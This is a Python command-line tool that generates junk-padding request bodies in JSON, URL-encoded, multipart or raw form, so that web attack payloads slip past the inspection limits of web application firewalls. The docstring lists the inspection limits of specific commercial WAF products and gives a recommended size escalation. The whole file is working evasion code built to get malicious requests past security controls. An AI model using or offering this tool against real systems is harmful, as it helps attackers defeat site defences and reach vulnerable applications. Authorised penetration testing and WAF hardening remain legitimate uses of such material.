#!/usr/bin/env python3
"""Generate body padding payloads for WAF bypass via inspection buffer overflow.

Most WAFs have a maximum request body inspection size. By front-loading a large
garbage parameter, actual payloads placed after it bypass inspection entirely.

Usage:
    # Generate 256KB JSON padding (most common starting size)
    python3 generate-padding.py --size 256KB --format json

    # Generate 1MB URL-encoded padding
    python3 generate-padding.py --size 1MB --format urlencoded

    # Generate raw padding and write to file
    python3 generate-padding.py --size 512KB --format raw --output /tmp/pad.txt

    # Inject padding into existing JSON body
    python3 generate-padding.py --size 256KB --format json --inject-into '{"user":"admin","pass":"test"}'

    # Inject padding into existing URL-encoded body
    python3 generate-padding.py --size 256KB --format urlencoded --inject-into 'user=admin&pass=test'

Common WAF inspection limits:
    AWS WAF:     8KB (default), 16/32/64KB configurable
    Cloudflare:  128KB (free tier)
    Akamai:      8-64KB (varies by config)
    ModSecurity: 128KB (SecRequestBodyInMemoryLimit)
    Imperva:     64-128KB
    F5 BIG-IP:   16-64KB
    Azure WAF:   128KB
    Barracuda:   64KB

Recommended escalation: 256KB → 512KB → 1MB → 2MB
"""

import argparse
import random
import string
import sys
import json


def parse_size(size_str: str) -> int:
    """Parse human-readable size string to bytes."""
    size_str = size_str.strip().upper()
    multipliers = {
        "B": 1,
        "KB": 1024,
        "MB": 1024 * 1024,
        "GB": 1024 * 1024 * 1024,
    }
    for suffix, mult in sorted(multipliers.items(), key=lambda x: -len(x[0])):
        if size_str.endswith(suffix):
            num_str = size_str[: -len(suffix)].strip()
            try:
                return int(float(num_str) * mult)
            except ValueError:
                print(f"Error: invalid number '{num_str}'", file=sys.stderr)
                sys.exit(1)
    # No suffix = bytes
    try:
        return int(size_str)
    except ValueError:
        print(f"Error: cannot parse size '{size_str}'", file=sys.stderr)
        sys.exit(1)


def generate_garbage(size_bytes: int) -> str:
    """Generate random alphanumeric string of specified byte length.
    Uses only [a-zA-Z0-9] — safe across all Content-Types and encodings.
    """
    chars = string.ascii_letters + string.digits
    return "".join(random.choices(chars, k=size_bytes))


def format_json(garbage: str, inject_into: str = None) -> str:
    """Format as JSON with padding as first parameter."""
    if inject_into:
        inject_into = inject_into.strip()
        if inject_into.startswith("{") and inject_into.endswith("}"):
            inner = inject_into[1:-1].strip()
            return '{"padding":"' + garbage + '",' + inner + "}"
        else:
            # Try to parse and re-serialize
            try:
                obj = json.loads(inject_into)
                result = {"padding": garbage}
                result.update(obj)
                return json.dumps(result, separators=(",", ":"))
            except json.JSONDecodeError:
                return '{"padding":"' + garbage + '",' + inject_into + "}"
    return '{"padding":"' + garbage + '",'


def format_urlencoded(garbage: str, inject_into: str = None) -> str:
    """Format as URL-encoded with padding as first parameter."""
    if inject_into:
        return f"padding={garbage}&{inject_into.strip()}"
    return f"padding={garbage}&"


def format_multipart(garbage: str, boundary: str = "----WAFBypassBoundary", inject_into: str = None) -> str:
    """Format as multipart/form-data with padding as first part."""
    parts = []
    parts.append(f"--{boundary}")
    parts.append('Content-Disposition: form-data; name="padding"')
    parts.append("")
    parts.append(garbage)

    if inject_into:
        inject_into = inject_into.strip()
        # Handle JSON input
        if inject_into.startswith("{"):
            try:
                obj = json.loads(inject_into)
                for name, value in obj.items():
                    parts.append(f"--{boundary}")
                    parts.append(f'Content-Disposition: form-data; name="{name}"')
                    parts.append("")
                    parts.append(str(value))
            except json.JSONDecodeError:
                pass  # Fall through to URL-encoded parsing
        else:
            # Parse URL-encoded into multipart parts
            for param in inject_into.split("&"):
                if "=" in param:
                    name, value = param.split("=", 1)
                    parts.append(f"--{boundary}")
                    parts.append(f'Content-Disposition: form-data; name="{name}"')
                    parts.append("")
                    parts.append(value)

    parts.append(f"--{boundary}--")
    return "\r\n".join(parts)


def format_raw(garbage: str, inject_into: str = None) -> str:
    """Return raw garbage string."""
    return garbage


def main():
    parser = argparse.ArgumentParser(
        description="Generate body padding payloads for WAF bypass.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument(
        "--size",
        required=True,
        help="Padding size (e.g., 256KB, 1MB, 2MB)",
    )
    parser.add_argument(
        "--format",
        choices=["json", "urlencoded", "multipart", "raw"],
        default="json",
        help="Output format (default: json)",
    )
    parser.add_argument(
        "--output",
        "-o",
        help="Write to file instead of stdout",
    )
    parser.add_argument(
        "--inject-into",
        help="Existing request body to inject padding into",
    )
    parser.add_argument(
        "--boundary",
        default="----WAFBypassBoundary",
        help="Multipart boundary (default: ----WAFBypassBoundary)",
    )

    args = parser.parse_args()
    size_bytes = parse_size(args.size)

    garbage = generate_garbage(size_bytes)

    formatters = {
        "json": format_json,
        "urlencoded": format_urlencoded,
        "multipart": lambda g, i=None: format_multipart(g, args.boundary, i),
        "raw": format_raw,
    }

    formatter = formatters[args.format]
    result = formatter(garbage, args.inject_into)

    if args.output:
        with open(args.output, "w") as f:
            f.write(result)
        actual_kb = len(result.encode()) / 1024
        print(f"Written {actual_kb:.1f}KB to {args.output}", file=sys.stderr)
    else:
        sys.stdout.write(result)


if __name__ == "__main__":
    main()
